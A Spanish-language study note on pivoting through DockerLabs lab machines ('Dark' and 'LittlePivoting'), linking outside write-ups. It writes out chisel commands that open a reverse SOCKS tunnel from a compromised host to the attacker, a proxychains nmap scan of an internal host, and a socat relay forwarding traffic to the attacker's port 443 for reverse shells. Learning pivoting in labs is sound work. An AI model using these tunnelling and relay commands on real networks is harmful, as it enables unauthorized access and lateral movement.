

# pivoting sencillo 

---
[Dockerlabs dark](https://dockerlabs.es/#/):  [write-up de joker Dark](https://medium.com/@joker.1073r/write-up-dark-dockerlabs-66a8b560e835)


![[DARK Dockerlabs.png]]


---

para que podamos la otra maquina nos vea vamos usar chisel 

en la maquina atacante vamos ejecutar el siguiente codigo 

``` bash
sudo ./chisel server --reverse -p 11 
```

en la maquina victima vamos a ejecutar el siguiente 

``` bash
./chisel client 10.10.10.1:11 R:socks
```

chisel nos va a hacer un tunel entre la maquina atacante y la maquina primera maquina pero esto hace que se cree un proxy 

usaremos una herramineta para poder hacer consultas osea si queremos hacer que esta corriendo en los puertos de la 2 maquina entonces usaremos 

``` bash
proxychains nmap -sT --top-ports 1000 20.20.20.3 -Pn -oN nmap_20.20.20.3  
```

pero si queremos hacer un revershell entonces vamos a socat 

socat es un PUENTE porque lo que va a ser el es decir todo lo que me llegue por un puerto lo voy a redireccionar a otro puerto de la maquina tal 


![[PIVITING SENCILLO.png]]


en este caso va ser mucho mas fácil pedir una reveshell 


en la maquina 2 vamos a ejecutar el socat de la siguiente manera 


``` bash 

./socat tcp-l:555,fork,reuseaddr tcp:10.10.10.1:443

```

explicación: 

 * `tcp-l:xxx` : nos va a decir que todo lo que nos llegue por el 555 es lo que se va redireccionar 
 * `tcp:xxx.xxx.xxx:XX` esto va ser la `IP` del siguiente nodo no necesariamente necesitamos que sea el de el atacante 


# pivoting complejo

----

[Dockelabs littelePivoting](https://dockerlabs.es/#/) :[ y vamos usa usar el write-up de joker ](https://medium.com/@joker.1073r/littlepivoting-dockerlabs-c008a5f7cb09)

![[litttlepivoting.png]]


----

en este vamos a hacer exactamente lo mismo que hicimos con 3 maquina pero ahora lo que va  cambiar va ser el 2 tunel de chisel y de socat para llegar hasta la 4 maquina 

![[Pasted image 20240619110613.png]]


antes de todo hay que tener en cuenta que no vamos a hacer el write-up de esta maquina lo que vamos a hacer es la expliaccion de como se realiza el pivoting osea solo a usar socat y chisel mas no hacer nada de explotación de vuls.

recuenta que si quieres ver el [write-up esta subido con joker](https://medium.com/@joker.1073r/littlepivoting-dockerlabs-c008a5f7cb09)

